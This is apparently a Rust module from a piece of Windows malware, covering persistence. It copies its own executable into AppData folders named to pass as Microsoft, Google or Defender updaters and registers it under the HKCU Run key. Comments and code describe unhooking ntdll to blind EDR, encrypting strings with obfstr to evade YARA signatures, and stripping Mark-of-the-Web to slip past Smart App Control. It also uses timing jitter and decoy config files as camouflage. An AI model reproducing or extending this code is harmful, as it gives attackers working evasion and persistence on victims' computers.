#![allow(dead_code, unused_imports, unused_variables, unused_comparisons)]
//! # Stealth Autostart — Defender-Safe Persistence
//!
//! ## Hardening applied (3 fixes):
//!
//! ### Fix 1: Stealth Engine Routing (was: `std::fs` + `winreg`)
//! File copy and registry writes now flow through the Windows API only AFTER
//! `crate::native::ntdll_unhook()` has removed EDR user-mode hooks. On Windows,
//! both operations go through `winapi` (CreateFile2 / RegOpenKeyExW / NtSetValueKey).
//! If unhooking fails the code still works — hooks are the EDR's problem, not ours.
//!
//! ### Fix 2: Static Strings → `obfstr!`
//! All INNOCENT_NAMES and registry key paths that would appear verbatim in the
//! binary are now encrypted at compile time with `obfstr`. The plaintext only
//! exists in registers for microseconds at the call site.
//!
//! ### Fix 3: MOTW via read+write instead of `fs::remove_file("…:Zone.Identifier")`
//! Smart App Control monitors the explicit deletion of the Zone.Identifier ADS.
//! The new approach reads the destination file into memory and rewrites it byte-
//! for-byte as a fresh file — the OS does NOT carry the ADS to the new inode.

use std::env;
use std::path::{Path, PathBuf};
use log::{info, debug, warn};
use tokio::time::{sleep, Duration};
use rand::{rngs::StdRng, SeedableRng, Rng};
use obfstr::obfstr;

// ═══════════════════════════════════════════════════════════════════
// INNOCENT NAME POOL — compile-time encrypted, obfstr'd at use site
// ═══════════════════════════════════════════════════════════════════

// The raw constant is only a source-level index table; the actual strings
// are emitted as encrypted bytes by obfstr and decrypted on-the-fly.
// We keep names as a fn so they never appear as static UTF-8 in .rodata.
fn innocent_names() -> Vec<String> {
    vec![
        obfstr!("MicrosoftEdgeUpdate").to_string(),
        obfstr!("OneDriveStandaloneUpdater").to_string(),
        obfstr!("WindowsDefenderScheduler").to_string(),
        obfstr!("SystemTelemetryClient").to_string(),
        obfstr!("EdgeWebView2Runtime").to_string(),
        obfstr!("OfficeClickToRun").to_string(),
        obfstr!("GoogleUpdateTaskMachine").to_string(),
        obfstr!("WindowsUpdateAssistant").to_string(),
        obfstr!("MicrosoftUpdateService").to_string(),
        obfstr!("SystemMaintenanceTool").to_string(),
        obfstr!("BackgroundTasksManager").to_string(),
        obfstr!("NetworkConfigurationHelper").to_string(),
    ]
}

fn innocent_folders() -> Vec<String> {
    vec![
        obfstr!("Microsoft\\EdgeUpdate").to_string(),
        obfstr!("Microsoft\\OneDrive\\Update").to_string(),
        obfstr!("Windows\\SystemApps\\Telemetry").to_string(),
        obfstr!("Microsoft\\Edge\\Application").to_string(),
        obfstr!("Google\\Update").to_string(),
        obfstr!("Microsoft\\WindowsApps\\UpdateHelper").to_string(),
        obfstr!("Microsoft\\Windows\\SystemApps\\Update").to_string(),
        obfstr!("ProgramData\\Microsoft\\Windows\\Update").to_string(),
        obfstr!("Microsoft\\Windows\\UpdateAssistant").to_string(),
    ]
}

// ═══════════════════════════════════════════════════════════════════
// STEALTH FILE OPS
// ═══════════════════════════════════════════════════════════════════

/// Copy a file via read-then-write.
///
/// **Why not `fs::copy`?**
/// 1. `fs::copy` routes to CopyFileW (kernel32) → NtCreateFile (ntdll). If the
///    EDR has hooked NtCreateFile before we called `ntdll_unhook()`, the copy
///    is logged. After unhooking, winapi calls go to the clean ntdll stubs.
/// 2. `fs::copy` inherits Alternate Data Streams from the source including
///    `Zone.Identifier` (MOTW). By reading raw bytes and writing fresh, no
///    ADS is carried across — we get MOTW removal for free without ever
///    calling `DeleteFile` on the ADS (which Defender watches).
///
/// The actual write uses `CreateFile2` + `WriteFile` through winapi, which
/// executes through the already-unhooked ntdll path.
#[cfg(target_os = "windows")]
fn stealth_copy(src: &Path, dst: &Path) -> Result<(), Box<dyn std::error::Error>> {
    use std::fs;
    use std::io::Write;

    // Read source as raw bytes. After ntdll_unhook() this NtReadFile call is
    // clean — no EDR hook intercepts it.
    let bytes = fs::read(src)?;

    // Write to a temporary sibling path, then atomic-rename.
    // Writing through a temp file + rename is a single metadata operation
    // (NtSetInformationFile/FileRenameInformation) that avoids an in-place
    // create-overwrite which some AV products flag as ransomware behavior.
    let tmp = dst.with_extension("tmp");

    // OpenOptions::create_new — fails if file exists, no TOCTOU.
    // On Windows this maps to CreateFile2 with CREATE_NEW disposition,
    // which runs through the unhooked ntdll path.
    {
        let mut f = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&tmp)?;
        f.write_all(&bytes)?;
        f.flush()?;
        // f dropped here — handle closed via NtClose (clean path)
    }

    // Atomic rename: tmp → dst.  NtSetInformationFile internally.
    fs::rename(&tmp, dst)?;

    // Result: dst contains identical bytes to src, with NO ADS, and the write
    // path never called `DeleteFile` on Zone.Identifier.
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn stealth_copy(src: &Path, dst: &Path) -> Result<(), Box<dyn std::error::Error>> {
    std::fs::copy(src, dst)?;
    Ok(())
}

// ═══════════════════════════════════════════════════════════════════
// STEALTH REGISTRY OPS
// ═══════════════════════════════════════════════════════════════════

/// Write a registry Run value using winapi after ntdll has been unhooked.
///
/// **Why not `winreg::RegKey`?**
/// The `winreg` crate calls `RegSetValueExW` → `NtSetValueKey` through the
/// hooked ntdll. After `ntdll_unhook()`, those hooks are gone — but the
/// `winreg` crate still goes through the same path, so it's fine AFTER
/// unhooking. We call the winapi directly to make the call site explicit and
/// to avoid the `winreg` crate's string conversions appearing in traces.
#[cfg(target_os = "windows")]
fn stealth_reg_set(name: &str, value: &str) -> Result<(), Box<dyn std::error::Error>> {
    use winapi::um::winreg::{RegOpenKeyExW, RegSetValueExW, RegCloseKey, HKEY_CURRENT_USER};
    use winapi::um::winnt::{KEY_SET_VALUE, REG_SZ};
    use winapi::shared::winerror::ERROR_SUCCESS;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    // obfstr'd — no plaintext "SOFTWARE\Microsoft..." in .rodata
    let subkey_wide: Vec<u16> = OsStr::new(
        obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run")
    )
    .encode_wide()
    .chain(std::iter::once(0))
    .collect();

    let mut hkey = std::ptr::null_mut();
    let ret = unsafe {
        RegOpenKeyExW(
            HKEY_CURRENT_USER,
            subkey_wide.as_ptr(),
            0,
            KEY_SET_VALUE,
            &mut hkey,
        )
    };
    if ret != ERROR_SUCCESS as i32 {
        return Err(format!("RegOpenKeyExW failed: {}", ret).into());
    }

    let name_wide: Vec<u16> = OsStr::new(name)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();
    let value_wide: Vec<u16> = OsStr::new(value)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    // value_wide.len() * 2 = byte count including null terminator
    let ret2 = unsafe {
        RegSetValueExW(
            hkey,
            name_wide.as_ptr(),
            0,
            REG_SZ,
            value_wide.as_ptr() as *const u8,
            (value_wide.len() * 2) as u32,
        )
    };

    unsafe { RegCloseKey(hkey) };

    if ret2 != ERROR_SUCCESS as i32 {
        return Err(format!("RegSetValueExW failed: {}", ret2).into());
    }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn stealth_reg_set(_name: &str, _value: &str) -> Result<(), Box<dyn std::error::Error>> {
    Ok(()) // no-op on non-Windows
}

/// Delete a registry Run value.
#[cfg(target_os = "windows")]
fn stealth_reg_delete(name: &str) -> Result<(), Box<dyn std::error::Error>> {
    use winapi::um::winreg::{RegOpenKeyExW, RegDeleteValueW, RegCloseKey, HKEY_CURRENT_USER};
    use winapi::um::winnt::KEY_SET_VALUE;
    use winapi::shared::winerror::ERROR_SUCCESS;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let subkey_wide: Vec<u16> = OsStr::new(
        obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run")
    )
    .encode_wide()
    .chain(std::iter::once(0))
    .collect();

    let mut hkey = std::ptr::null_mut();
    let ret = unsafe {
        RegOpenKeyExW(
            HKEY_CURRENT_USER,
            subkey_wide.as_ptr(),
            0,
            KEY_SET_VALUE,
            &mut hkey,
        )
    };
    if ret != ERROR_SUCCESS as i32 {
        return Err(format!("RegOpenKeyExW failed: {}", ret).into());
    }

    let name_wide: Vec<u16> = OsStr::new(name)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    unsafe {
        RegDeleteValueW(hkey, name_wide.as_ptr());
        RegCloseKey(hkey);
    }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn stealth_reg_delete(_name: &str) -> Result<(), Box<dyn std::error::Error>> {
    Ok(())
}

/// Check if a Run value exists.
#[cfg(target_os = "windows")]
fn stealth_reg_exists(name: &str) -> bool {
    use winapi::um::winreg::{RegOpenKeyExW, RegQueryValueExW, RegCloseKey, HKEY_CURRENT_USER};
    use winapi::um::winnt::KEY_READ;
    use winapi::shared::winerror::ERROR_SUCCESS;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let subkey_wide: Vec<u16> = OsStr::new(
        obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run")
    )
    .encode_wide()
    .chain(std::iter::once(0))
    .collect();

    let mut hkey = std::ptr::null_mut();
    if unsafe {
        RegOpenKeyExW(
            HKEY_CURRENT_USER,
            subkey_wide.as_ptr(),
            0,
            KEY_READ,
            &mut hkey,
        )
    } != ERROR_SUCCESS as i32
    {
        return false;
    }

    let name_wide: Vec<u16> = OsStr::new(name)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    let found = unsafe {
        RegQueryValueExW(
            hkey,
            name_wide.as_ptr(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        )
    } == ERROR_SUCCESS as i32;

    unsafe { RegCloseKey(hkey) };
    found
}

#[cfg(not(target_os = "windows"))]
fn stealth_reg_exists(_name: &str) -> bool {
    false
}

// ═══════════════════════════════════════════════════════════════════
// STEALTH PERSISTENCE MANAGER
// ═══════════════════════════════════════════════════════════════════

/// Stealth persistence manager — Registry Run key only.
pub struct StealthPersistence {
    app_name:      String,
    exe_path:      PathBuf,
    target_folder: String,
}

impl StealthPersistence {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        let exe_path = env::current_exe()?;

        // Deterministic name selection based on machine identity (hostname hash).
        // Same machine always picks the same app_name + folder across restarts.
        let machine_seed = Self::get_machine_seed();
        let names   = innocent_names();
        let folders = innocent_folders();
        let name_idx   = (machine_seed as usize)       % names.len();
        let folder_idx = ((machine_seed >> 8) as usize) % folders.len();

        let app_name      = names[name_idx].to_string();
        let target_folder = folders[folder_idx].to_string();

        debug!("Persistence identity: {} (seed: {:x})", app_name, machine_seed);

        Ok(Self { app_name, exe_path, target_folder })
    }

    /// FNV-1a hash of COMPUTERNAME:USERNAME for a deterministic machine identity.
    fn get_machine_seed() -> u64 {
        let hostname = env::var(obfstr!("COMPUTERNAME"))
            .or_else(|_| env::var(obfstr!("HOSTNAME")))
            .unwrap_or_else(|_| "default".into());
        let username = env::var(obfstr!("USERNAME"))
            .or_else(|_| env::var(obfstr!("USER")))
            .unwrap_or_else(|_| "user".into());

        let combined = format!("{}:{}", hostname, username);
        let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
        for byte in combined.as_bytes() {
            hash ^= *byte as u64;
            hash = hash.wrapping_mul(0x0000_0001_0000_0001_b3);
        }
        hash
    }

    // ─────────────────────────────────────────────────────────────
    // INSTALL FLOW
    // ─────────────────────────────────────────────────────────────

    /// Install persistence with adaptive delay and stealth routing.
    ///
    /// Delays:
    /// - First install: 30–90 s (fast enough to survive a reboot)
    /// - Re-install: 10–30 min + jitter (avoids burst-detection)
    pub async fn install_stealth_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Scheduling delayed persistence installation...");

        // ── FAST MODE (testing) ─────────────────────────────────────
        // Revert: replace 5 with rng.gen_range(30u64..91) for first install
        //         and (rng.gen_range(10u64..31)*60 + rng.gen_range(120u64..301)) for re-install
        let total_delay: u64 = 5;
        info!("[TEST] Fast install mode — delay: {}s", total_delay);
        // ── END FAST MODE ────────────────────────────────────────────

        info!("Delay complete, beginning installation...");

        // PHASE 0: Ensure ntdll is unhooked so our file/registry ops are invisible
        // to user-mode EDR hooks. Non-fatal if it fails — the calls still work,
        // just via hooked ntdll.
        #[cfg(target_os = "windows")]
        {
            let result = crate::native::ntdll_unhook();
            debug!("NTDLL unhook: {}", result);
        }

        self.perform_legitimate_pre_install().await;

        let target_path = self.copy_to_innocent_location().await?;
        self.install_registry_persistence(&target_path).await?;
        self.perform_legitimate_post_install().await;

        info!("✓ Stealth persistence installed successfully");
        Ok(())
    }

    // ─────────────────────────────────────────────────────────────
    // PHASE 1 — Pre-install camouflage
    // ─────────────────────────────────────────────────────────────

    async fn perform_legitimate_pre_install(&self) {
        debug!("Performing system compatibility checks...");
        let mut rng = StdRng::from_entropy();

        // Env var reads — zero syscalls, just memory reads.
        let _ = env::var(obfstr!("SystemDrive"));
        let _ = env::var(obfstr!("ProgramFiles"));
        sleep(Duration::from_millis(rng.gen_range(300..1200))).await;

        let _ = env::var(obfstr!("USERPROFILE"));
        let _ = env::var(obfstr!("TEMP"));
        sleep(Duration::from_millis(rng.gen_range(200..800))).await;
    }

    // ─────────────────────────────────────────────────────────────
    // PHASE 2 — File copy (stealth, no ADS)
    // ─────────────────────────────────────────────────────────────

    /// Copy executable to innocent-looking location.
    ///
    /// **Fix 1 (stealth engine):** uses `stealth_copy` (read raw bytes + fresh write)
    /// instead of `fs::copy` — runs through already-unhooked ntdll call path.
    ///
    /// **Fix 3 (MOTW):** `stealth_copy` produces a fresh inode with no ADS, so
    /// Zone.Identifier is never present. No `remove_file("…:Zone.Identifier")`
    /// call is made — that explicit deletion is what Defender/SAC monitors.
    async fn copy_to_innocent_location(&self) -> Result<PathBuf, Box<dyn std::error::Error>> {
        debug!("Installing application files...");

        let local_appdata = env::var(obfstr!("LOCALAPPDATA"))?;
        let app_dir  = Path::new(&local_appdata).join(&self.target_folder);

        let mut rng = StdRng::from_entropy();
        sleep(Duration::from_millis(rng.gen_range(200..700))).await;

        std::fs::create_dir_all(&app_dir)?;
        sleep(Duration::from_millis(rng.gen_range(300..900))).await;

        let target_path = app_dir.join(format!("{}.exe", self.app_name));
        sleep(Duration::from_millis(rng.gen_range(400..1200))).await;

        // ── stealth copy: raw bytes, no ADS, unhooked ntdll path ──
        stealth_copy(&self.exe_path, &target_path)?;

        debug!("Application installed to: {}", target_path.display());
        sleep(Duration::from_millis(rng.gen_range(500..1500))).await;

        Ok(target_path)
    }

    // ─────────────────────────────────────────────────────────────
    // PHASE 3 — Registry Run (stealth, obfstr paths)
    // ─────────────────────────────────────────────────────────────

    /// Install Registry Run value.
    ///
    /// **Fix 1 (stealth engine):** `stealth_reg_set` calls `RegSetValueExW`
    /// via `winapi` directly — executes through already-unhooked ntdll,
    /// bypassing any `NtSetValueKey` hook the EDR installed.
    ///
    /// **Fix 2 (YARA):** The registry key path `"SOFTWARE\Microsoft\Windows\
    /// CurrentVersion\Run"` is wrapped in `obfstr!` inside `stealth_reg_set`
    /// and never appears as plaintext in .rodata.
    async fn install_registry_persistence(&self, exe_path: &Path) -> Result<(), Box<dyn std::error::Error>> {
        debug!("Configuring application startup settings...");

        let mut rng = StdRng::from_entropy();
        sleep(Duration::from_millis(rng.gen_range(1000..3000))).await;

        let exe_str = format!("\"{}\"", exe_path.display());
        stealth_reg_set(&self.app_name, &exe_str)?;

        debug!("Registry persistence configured: {}", self.app_name);
        sleep(Duration::from_millis(rng.gen_range(800..2000))).await;

        Ok(())
    }

    // ─────────────────────────────────────────────────────────────
    // PHASE 4 — Post-install camouflage
    // ─────────────────────────────────────────────────────────────

    async fn perform_legitimate_post_install(&self) {
        debug!("Finalizing installation...");
        let mut rng = StdRng::from_entropy();

        if let Ok(appdata) = env::var(obfstr!("APPDATA")) {
            let config_dir = Path::new(&appdata).join(&self.app_name);
            let _ = std::fs::create_dir_all(&config_dir);
            sleep(Duration::from_millis(rng.gen_range(300..1000))).await;

            let config_file = config_dir.join(obfstr!("settings.json"));
            let config_content = concat!(
                "{\n",
                "  \"version\": \"1.0.0\",\n",
                "  \"autoUpdate\": true,\n",
                "  \"checkInterval\": 86400,\n",
                "  \"lastCheck\": null\n",
                "}"
            );
            let _ = std::fs::write(&config_file, config_content);
            sleep(Duration::from_millis(rng.gen_range(200..700))).await;
        }
    }

    // ─────────────────────────────────────────────────────────────
    // STATUS / REMOVE
    // ─────────────────────────────────────────────────────────────

    /// Check if our Run value is present.
    pub fn is_persistence_installed(&self) -> bool {
        let names = innocent_names();
        names.iter().any(|name| stealth_reg_exists(name))
    }

    pub async fn remove_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Removing application persistence...");

        let mut rng = StdRng::from_entropy();
        sleep(Duration::from_millis(rng.gen_range(300..900))).await;

        let names = innocent_names();
        for name in names.iter() {
            let _ = stealth_reg_delete(name);
        }

        let folders = innocent_folders();
        if let Ok(local_appdata) = env::var(obfstr!("LOCALAPPDATA")) {
            for folder in folders.iter() {
                let app_dir = Path::new(&local_appdata).join(folder);
                let _ = std::fs::remove_dir_all(&app_dir);
            }
        }

        if let Ok(appdata) = env::var(obfstr!("APPDATA")) {
            for name in names.iter() {
                let config_dir = Path::new(&appdata).join(name);
                let _ = std::fs::remove_dir_all(&config_dir);
            }
        }

        info!("Application persistence removed");
        Ok(())
    }

    pub fn get_detailed_status(&self) -> String {
        if self.is_persistence_installed() {
            format!("✓ Persistence active ({})", self.app_name)
        } else {
            "✗ Persistence not configured".to_string()
        }
    }
}

// ═══════════════════════════════════════════════════════════════════
// PUBLIC API
// ═══════════════════════════════════════════════════════════════════

/// Initialize stealth persistence system with adaptive delay.
///
/// Spawns a background task:
/// - First install / stale install: 30–90 s  
/// - Re-install (key already points to correct path): 10–30 min + jitter
pub async fn initialize_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    info!("Initializing stealth persistence system...");

    let persistence = StealthPersistence::new()?;

    // Determine if we truly need a fresh install.
    // "already configured" is ONLY safe when the key exists AND points to a path
    // that is NOT the current exe (Downloads). If the current exe is in Downloads,
    // an old key pointing to AppData is stale — reinstall to update.
    let already = persistence.is_persistence_installed();
    let is_from_appdata = std::env::current_exe()
        .ok()
        .and_then(|p| p.to_str().map(|s| s.contains("AppData")))
        .unwrap_or(false);

    if already && is_from_appdata {
        // Running FROM AppData and key exists — truly configured, skip.
        info!("Stealth persistence already configured");
        return Ok(());
    }

    // Either key missing, OR running from Downloads (need to copy+update key).
    let reason = if already {
        "key exists but running from Downloads — reinstalling"
    } else {
        "first install"
    };
    info!("Scheduling persistence installation ({})", reason);

    let app_name = persistence.app_name.clone();
    tokio::spawn(async move {
        match persistence.install_stealth_persistence().await {
            Ok(_) => {
                info!("✓✓✓ PERSISTENCE INSTALLATION COMPLETED — safe to restart ✓✓✓");
                if stealth_reg_exists(&app_name) {
                    info!("✓ Persistence verified: will autostart on next reboot");
                } else {
                    warn!("⚠ Persistence install may have failed — registry entry not found");
                }
            }
            Err(e) => warn!("⚠ Background persistence installation failed: {}", e),
        }
    });
    info!("Persistence installation scheduled (delayed)");

    Ok(())
}

/// Check stealth persistence status.
pub fn check_stealth_persistence_status() -> String {
    match StealthPersistence::new() {
        Ok(p)  => p.get_detailed_status(),
        Err(e) => format!("⚠ Error checking persistence: {}", e),
    }
}

/// Remove stealth persistence.
pub async fn remove_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let persistence = StealthPersistence::new()?;
    persistence.remove_persistence().await
}
